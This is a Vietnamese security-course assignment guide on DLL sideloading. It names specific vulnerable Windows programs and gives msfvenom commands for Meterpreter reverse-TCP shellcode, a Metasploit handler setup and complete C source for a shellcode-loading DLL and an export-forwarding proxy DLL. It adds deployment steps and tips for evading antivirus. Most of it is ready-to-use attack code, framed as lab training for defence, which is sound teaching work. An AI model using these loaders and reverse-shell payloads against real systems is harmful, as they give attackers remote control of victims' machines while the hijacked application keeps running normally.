# HƯỚNG DẪN CHI TIẾT BÀI TẬP 2: DLL Sideloading Vulnerability Analysis and Exploitation

## MỤC LỤC
1. [Tổng quan đề bài](#1-tổng-quan-đề-bài)
2. [Môi trường cần chuẩn bị](#2-môi-trường-cần-chuẩn-bị)
3. [PHASE 1: Tìm 3 ứng dụng vulnerable](#3-phase-1-tìm-3-ứng-dụng-vulnerable-to-dll-sideloading)
4. [PHASE 2: Viết Exploit DLL cho từng ứng dụng](#4-phase-2-viết-exploit-dll-cho-từng-ứng-dụng)
5. [PHASE 3: Demo khai thác với Meterpreter payload](#5-phase-3-demo-khai-thác-với-meterpreter-payload)
6. [PHASE 4: Viết báo cáo và nộp bài](#6-phase-4-viết-báo-cáo-và-nộp-bài)

---

## 1. Tổng quan đề bài

**Yêu cầu:** Tìm **3 ứng dụng** trên Windows bị dính lỗi DLL Hijacking/Sideloading, viết DLL khai thác chạy **Metasploit Meterpreter payload**, và demo thành công.

**Nộp bài gồm:**
- Source code exploit DLL cho cả 3 ứng dụng + README
- File DLL đã compile (release) + ứng dụng vulnerable
- Báo cáo chi tiết

---

## 2. Môi trường cần chuẩn bị

### Máy tấn công (Kali Linux / máy chạy Metasploit)
- Metasploit Framework (`msfconsole`)
- `msfvenom` để tạo shellcode

### Máy nạn nhân (Windows 10/11 - VM)
- Visual Studio 2019/2022 (để compile DLL C/C++)
- Process Monitor (Procmon) — Sysinternals
- x64dbg hoặc xdbg debugger
- PeBear (xem PE headers, ordinal numbers)
- Developer Command Prompt (có `dumpbin.exe`)
- Tắt Windows Defender / Real-time protection (để test)

---

## 3. PHASE 1: Tìm 3 ứng dụng vulnerable to DLL Sideloading

### Phương pháp tổng quát: Dùng Process Monitor (Procmon)

Đây là phương pháp chính được dạy trong tài liệu Module 05.

#### Bước 1: Mở Procmon và thiết lập Filter

1. Mở **Process Monitor** (Run as Administrator)
2. Vào **Filter → Filter...** (Ctrl+L)
3. Thêm các filter sau:

```
Column          Relation    Value               Action
─────────────────────────────────────────────────────
Result          is          NAME NOT FOUND       Include
Path            ends with   .dll                 Include
```

4. Nhấn **Add** cho từng rule → **Apply** → **OK**

**Giải thích:** Filter này lọc tất cả thao tác mà một ứng dụng cố load một file DLL nhưng **không tìm thấy** (NAME NOT FOUND). Đây chính là cơ hội sideloading — ta sẽ đặt DLL độc hại ở vị trí đó.

#### Bước 2: Chạy các ứng dụng và quan sát

1. Bật Capture (Ctrl+E) trong Procmon
2. Lần lượt mở các ứng dụng bạn muốn test
3. Quan sát kết quả: tìm các dòng có **Result = NAME NOT FOUND** và **Path trỏ đến thư mục của ứng dụng**

**Lưu ý quan trọng:** Chỉ chọn những DLL mà ứng dụng tìm **trong thư mục của chính nó** (theo DLL Search Order). Nếu ứng dụng tìm DLL trong `C:\Windows\System32` thì KHÔNG khai thác được (cần quyền admin để ghi vào đó).

#### Bước 3: Gợi ý 3 ứng dụng dễ khai thác

Dưới đây là một số ứng dụng phổ biến thường bị DLL Sideloading. Bạn cần **tự verify bằng Procmon** trên máy mình:

##### Ứng dụng 1: GUP.exe (Notepad++ Updater)
- **Vị trí:** `C:\Program Files\Notepad++\updater\GUP.exe`
- **DLL bị thiếu:** `libcurl.dll`
- **Đặc điểm:** GUP.exe load `libcurl.dll` từ thư mục của nó. Ta có thể đặt DLL giả mạo ở đó.
- **Cần proxy:** Có — phải forward các hàm `curl_easy_*` sang DLL gốc (rename gốc thành `gup.dll`)

##### Ứng dụng 2: Ứng dụng portable bất kỳ (ví dụ: OpenHardwareMonitor)
- **DLL bị thiếu:** `DWrite.dll` hoặc các DLL khác
- **Đặc điểm:** Nhiều ứng dụng .NET hoặc WPF load `DWrite.dll` từ thư mục hiện tại
- **Cần proxy:** Có thể — forward `DWriteCreateFactory`

##### Ứng dụng 3: msdtc.exe (Microsoft Distributed Transaction Coordinator)
- **Vị trí:** `C:\Windows\System32\msdtc.exe`
- **DLL bị thiếu:** `oci.dll` (Oracle Call Interface)
- **Đặc điểm:** msdtc.exe tìm `oci.dll` nhưng không tìm thấy → NAME NOT FOUND
- **Cần proxy:** Không (DLL không tồn tại sẵn, không cần forward gì)
- **Lưu ý:** Cần copy msdtc.exe ra thư mục khác để test (vì System32 cần admin)

> **⚠️ QUAN TRỌNG:** Bạn PHẢI tự tìm bằng Procmon trên chính máy mình. Danh sách trên chỉ là gợi ý. Giảng viên muốn thấy bạn thực sự biết cách dùng Procmon để phát hiện vulnerability.

#### Bước 4: Thu thập bằng chứng (Evidence)

Cho mỗi ứng dụng tìm được, chụp screenshot:

1. **Screenshot Procmon** hiển thị dòng NAME NOT FOUND (ghi rõ Process Name, Path, Result)
2. **Screenshot `dumpbin /IMPORTS`** cho thấy ứng dụng import DLL đó:
   ```cmd
   dumpbin.exe /IMPORTS "C:\path\to\vulnerable_app.exe"
   ```
3. Nếu DLL gốc tồn tại (cần proxy), dùng **PeBear** chụp screenshot ordinal numbers của các exported functions

---

## 4. PHASE 2: Viết Exploit DLL cho từng ứng dụng

### Bước 1: Xác định hàm cần export

Có 2 trường hợp:

#### Trường hợp A: DLL gốc KHÔNG tồn tại (ví dụ: oci.dll cho msdtc.exe)
→ Chỉ cần export đúng hàm mà ứng dụng gọi.

**Cách tìm hàm bằng x64dbg:**
1. Mở ứng dụng trong x64dbg
2. Đặt breakpoint tại `GetProcAddress`
3. Chạy chương trình → khi break, xem tham số thứ 2 = tên hàm cần tìm

**Hoặc dùng `dumpbin /IMPORTS`:**
```cmd
dumpbin.exe /IMPORTS "C:\path\to\app.exe"
```
→ Tìm section import của DLL target → thấy tên hàm

#### Trường hợp B: DLL gốc CÓ tồn tại (ví dụ: libcurl.dll cho GUP.exe)
→ Cần **DLL Proxying**: forward các hàm gốc sang DLL gốc (đã rename).

**Cách tìm hàm cần proxy:**
1. Dùng `dumpbin /IMPORTS` trên ứng dụng → liệt kê tất cả hàm imported từ DLL target
2. Dùng **PeBear** mở DLL gốc → xem ordinal number của từng exported function
3. Xác định hàm nào cần proxy (forward) và hàm nào sẽ chứa payload

### Bước 2: Tạo Meterpreter Shellcode bằng msfvenom

Trên máy Kali:

```bash
# Shellcode dạng C cho reverse shell
msfvenom -p windows/x64/meterpreter/reverse_tcp \
    LHOST=<IP_MÁY_KALI> \
    LPORT=4444 \
    -f c \
    -o shellcode.c

# Hoặc dạng raw để embed
msfvenom -p windows/x64/meterpreter/reverse_tcp \
    LHOST=<IP_MÁY_KALI> \
    LPORT=4444 \
    -f raw \
    -o payload.bin
```

### Bước 3: Viết code DLL

#### Template A: DLL đơn giản (không cần proxy) — cho trường hợp DLL gốc không tồn tại

```c
// exploit_simple.c
// Dùng cho: msdtc.exe → oci.dll (hoặc tương tự)
#include <Windows.h>
#include <stdio.h>

// === METERPRETER SHELLCODE ===
// Paste shellcode từ msfvenom vào đây
unsigned char shellcode[] = 
    "\xfc\x48\x83\xe4\xf0..."  // <-- thay bằng shellcode thật
    ;

SIZE_T shellcodeSize = sizeof(shellcode);

// Hàm chạy payload trong thread riêng
DWORD WINAPI RunPayload(LPVOID lpParam) {
    PVOID pExecMem = NULL;
    DWORD dwOldProtect = 0;

    // Cấp phát vùng nhớ RW
    pExecMem = VirtualAlloc(NULL, shellcodeSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (pExecMem == NULL) return 1;

    // Copy shellcode vào
    memcpy(pExecMem, shellcode, shellcodeSize);

    // Đổi permission sang RX để execute
    if (!VirtualProtect(pExecMem, shellcodeSize, PAGE_EXECUTE_READ, &dwOldProtect))
        return 1;

    // Chạy shellcode
    ((void(*)())pExecMem)();

    return 0;
}

// Export hàm mà ứng dụng cần (ví dụ cho msdtc.exe cần DtcMainExt)
// Tìm tên hàm bằng dumpbin hoặc x64dbg
extern __declspec(dllexport) PVOID DtcMainExt() {
    // Không cần làm gì thực sự, chỉ return
    return NULL;
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD dwReason, LPVOID lpReserved) {
    switch (dwReason) {
        case DLL_PROCESS_ATTACH:
            // Chạy payload trong thread riêng để tránh Loader Lock
            CreateThread(NULL, 0, RunPayload, NULL, 0, NULL);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DETACH:
            break;
    }
    return TRUE;
}
```

> **⚠️ Tại sao dùng `CreateThread`?**
> Vì `DllMain` chạy dưới **Loader Lock** — nếu gọi trực tiếp shellcode (hoặc bất kỳ hàm nào gọi `LoadLibrary` bên trong), sẽ bị **deadlock**. `CreateThread` chạy payload ở thread riêng, tránh vấn đề này.

#### Template B: DLL có Proxy (forward hàm) — cho trường hợp DLL gốc tồn tại

```c
// exploit_proxy.c
// Dùng cho: GUP.exe → libcurl.dll (rename gốc thành gup.dll)
#include <Windows.h>

// === PROXY FORWARDING ===
// Forward các hàm mà ứng dụng import sang DLL gốc (đã rename)
// Tìm ordinal bằng PeBear, tên hàm bằng dumpbin /IMPORTS
#pragma comment(linker, "/export:curl_easy_setopt=gup.curl_easy_setopt,@14")
#pragma comment(linker, "/export:curl_easy_cleanup=gup.curl_easy_cleanup,@1")
#pragma comment(linker, "/export:curl_easy_perform=gup.curl_easy_perform,@10")
// Thêm tất cả hàm khác mà dumpbin /IMPORTS liệt kê...

// === METERPRETER SHELLCODE ===
unsigned char shellcode[] = 
    "\xfc\x48\x83\xe4\xf0..."  // <-- thay bằng shellcode thật
    ;
SIZE_T shellcodeSize = sizeof(shellcode);

DWORD WINAPI RunPayload(LPVOID lpParam) {
    PVOID pExecMem = NULL;
    DWORD dwOldProtect = 0;

    pExecMem = VirtualAlloc(NULL, shellcodeSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (pExecMem == NULL) return 1;
    memcpy(pExecMem, shellcode, shellcodeSize);
    if (!VirtualProtect(pExecMem, shellcodeSize, PAGE_EXECUTE_READ, &dwOldProtect))
        return 1;
    ((void(*)())pExecMem)();
    return 0;
}

// Hàm mà ta "chiếm" — không forward mà chạy payload
// Chọn 1 hàm (thường là hàm được gọi đầu tiên) để chèn payload
typedef PVOID(WINAPI* fnOriginal)();

extern __declspec(dllexport) PVOID curl_easy_init() {
    HANDLE hModule = NULL;
    fnOriginal pOriginal = NULL;

    // Chạy payload trong thread riêng
    CreateThread(NULL, 0, RunPayload, NULL, 0, NULL);

    // Load DLL gốc (đã rename) và forward hàm gốc
    if (!(hModule = LoadLibrary(L"gup.dll")))
        return NULL;
    if (!(pOriginal = (fnOriginal)GetProcAddress(hModule, "curl_easy_init")))
        return NULL;

    // Gọi hàm gốc để ứng dụng vẫn hoạt động bình thường
    return pOriginal();
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD dwReason, LPVOID lpReserved) {
    switch (dwReason) {
        case DLL_PROCESS_ATTACH:
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DETACH:
            break;
    }
    return TRUE;
}
```

> **Giải thích DLL Proxying:**
> 1. `#pragma comment(linker, "/export:...")` — Forward hầu hết hàm sang DLL gốc (đã rename thành `gup.dll`)
> 2. Chọn 1 hàm (ví dụ `curl_easy_init`) để "chiếm" — khi ứng dụng gọi hàm này, ta chạy payload rồi vẫn gọi hàm gốc
> 3. Ứng dụng vẫn chạy bình thường → ít bị nghi ngờ

#### Template C: Export bằng ordinal (Module Definition File)

Nếu ứng dụng import hàm bằng ordinal (số) thay vì tên, dùng file `.def`:

**File `exports.def`:**
```
LIBRARY "oci"
EXPORTS
    DtcMainExt  @4
```

Trong Visual Studio: **Project → Properties → Linker → Input → Module Definition File** → nhập `exports.def`

### Bước 4: Compile DLL

Trong Visual Studio:
1. Tạo project mới: **DLL (Dynamic-Link Library)**
2. Chọn platform: **x64** (hoặc x86 tùy ứng dụng target)
3. Configuration: **Release**
4. Paste code vào
5. Build → Output: `exploit.dll`
6. **Rename** file DLL output thành tên DLL mà ứng dụng tìm (ví dụ: `oci.dll`, `libcurl.dll`, `DWrite.dll`)

---

## 5. PHASE 3: Demo khai thác với Meterpreter payload

### Bước 1: Setup Metasploit Listener (trên Kali)

```bash
msfconsole

use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST <IP_MÁY_KALI>
set LPORT 4444
run
```

### Bước 2: Deploy DLL lên máy Windows

Cho mỗi ứng dụng (lặp lại 3 lần):

#### Nếu KHÔNG cần proxy:
1. Copy file DLL exploit (đã rename đúng tên) vào **thư mục của ứng dụng**
   ```
   Ví dụ: Copy oci.dll vào cùng thư mục với msdtc.exe
   ```
2. Chạy ứng dụng

#### Nếu CẦN proxy:
1. **Rename** DLL gốc thành tên khác (ví dụ: `libcurl.dll` → `gup.dll`)
2. Copy DLL exploit vào thư mục, đặt tên DLL gốc (ví dụ: đặt tên `libcurl.dll`)
3. Chạy ứng dụng

### Bước 3: Verify kết quả

1. Trên Kali: kiểm tra Metasploit có nhận được session không
   ```
   [*] Meterpreter session 1 opened (10.0.0.5:4444 -> 10.0.0.10:52431)
   meterpreter > getuid
   meterpreter > sysinfo
   ```

2. **Chụp screenshot** cho mỗi ứng dụng:
   - Ứng dụng đang chạy trên Windows
   - Meterpreter session đã mở trên Kali
   - Output `getuid` và `sysinfo`

### Bước 4: Lặp lại cho cả 3 ứng dụng

Mỗi ứng dụng = 1 bộ screenshots riêng.

---

## 6. PHASE 4: Viết báo cáo và nộp bài

### Cấu trúc thư mục nộp bài

```
Assignment02_DLL_Sideloading/
├── README.md                          ← Hướng dẫn compile và chạy
├── Report/
│   └── DLL_Sideloading_Report.pdf     ← Báo cáo chi tiết
├── App1_<TênỨngDụng>/
│   ├── source/
│   │   └── exploit.c                  ← Source code DLL
│   │   └── exports.def               ← (nếu có)
│   ├── compiled/
│   │   └── <tên_dll>.dll              ← DLL đã compile (Release x64)
│   └── vulnerable_app/
│       └── <app>.exe                  ← Ứng dụng vulnerable
├── App2_<TênỨngDụng>/
│   ├── source/
│   ├── compiled/
│   └── vulnerable_app/
└── App3_<TênỨngDụng>/
    ├── source/
    ├── compiled/
    └── vulnerable_app/
```

### Nội dung báo cáo (Report)

Báo cáo nên gồm các phần sau cho **mỗi ứng dụng**:

#### 1. Identification (Nhận diện)
- Tên ứng dụng, phiên bản, nguồn download
- DLL bị vulnerable
- Screenshot Procmon hiển thị NAME NOT FOUND
- Screenshot `dumpbin /IMPORTS` cho thấy hàm imported
- Giải thích TẠI SAO ứng dụng này bị vulnerable (DLL Search Order)

#### 2. Analysis (Phân tích)
- Hàm nào cần export? (tìm bằng cách nào: dumpbin, x64dbg, PeBear)
- Có cần proxy không? Nếu có, liệt kê các hàm cần forward
- Screenshot PeBear nếu cần xem ordinal

#### 3. Exploitation (Khai thác)
- Source code DLL exploit (có comment giải thích)
- Cách compile (Visual Studio settings)
- Các bước deploy:
  - Rename DLL gốc (nếu cần)
  - Copy DLL exploit vào đúng vị trí
  - Chạy ứng dụng
- Screenshot kết quả: Meterpreter session opened

#### 4. Challenges & Solutions (Thử thách & Giải pháp)
- Vấn đề gặp phải (ví dụ: Loader Lock, hàm sai ordinal, crash)
- Cách giải quyết

### Nội dung README.md

```markdown
# Assignment 02 - DLL Sideloading

## Môi trường
- Windows 10/11 x64
- Visual Studio 2022
- Kali Linux (Metasploit)

## Cách compile
1. Mở Visual Studio → New Project → DLL
2. Platform: x64, Configuration: Release
3. Copy source code từ thư mục source/ vào project
4. Nếu có file .def: Project → Properties → Linker → Input → Module Definition File
5. Build Solution

## Cách chạy
### App 1: <Tên>
1. Copy <tên>.dll vào <đường_dẫn>
2. (Nếu proxy) Rename DLL gốc thành <tên_mới>
3. Setup listener: msfconsole → use exploit/multi/handler → set PAYLOAD ... → run
4. Chạy <app>.exe
5. Kiểm tra Meterpreter session

### App 2: ...
### App 3: ...
```

---

## PHỤ LỤC: Checklist trước khi nộp

- [ ] Tìm được 3 ứng dụng vulnerable (có screenshot Procmon)
- [ ] Mỗi ứng dụng có source code DLL exploit riêng
- [ ] DLL đã compile thành công (Release, x64)
- [ ] Demo thành công: Meterpreter session opened cho cả 3 ứng dụng
- [ ] Có screenshot chứng minh cho từng bước
- [ ] README.md hướng dẫn compile và chạy
- [ ] Báo cáo chi tiết đầy đủ 4 phần cho mỗi ứng dụng
- [ ] Tất cả file được tổ chức đúng cấu trúc thư mục

---

## PHỤ LỤC: Các lỗi thường gặp và cách sửa

| Lỗi | Nguyên nhân | Cách sửa |
|-----|-------------|----------|
| Ứng dụng crash ngay khi mở | DLL không export đúng hàm hoặc sai ordinal | Kiểm tra lại dumpbin /IMPORTS và PeBear |
| Ứng dụng mở nhưng không có Meterpreter | Payload không chạy, hoặc bị Defender chặn | Tắt Real-time Protection; kiểm tra LHOST/LPORT |
| Ứng dụng bị treo (hang) | Loader Lock — gọi payload trực tiếp trong DllMain | Dùng CreateThread để chạy payload |
| "Entry point not found" | Thiếu exported function | Thêm hàm export hoặc kiểm tra lại file .def |
| Proxy forwarding thất bại | Sai tên DLL gốc đã rename, hoặc sai ordinal | Kiểm tra lại tên file rename và ordinal trong PeBear |
| Shellcode bị detect | Windows Defender hoặc AV phát hiện | Tắt AV khi demo; hoặc dùng msfvenom với encoder |

---

> **Lưu ý cuối:** Bài tập này yêu cầu bạn thực hành trên **môi trường lab riêng** (VM). Không sử dụng kỹ thuật này trên hệ thống không được phép. Mục đích là hiểu cách tấn công để phòng thủ tốt hơn (Blue Team).
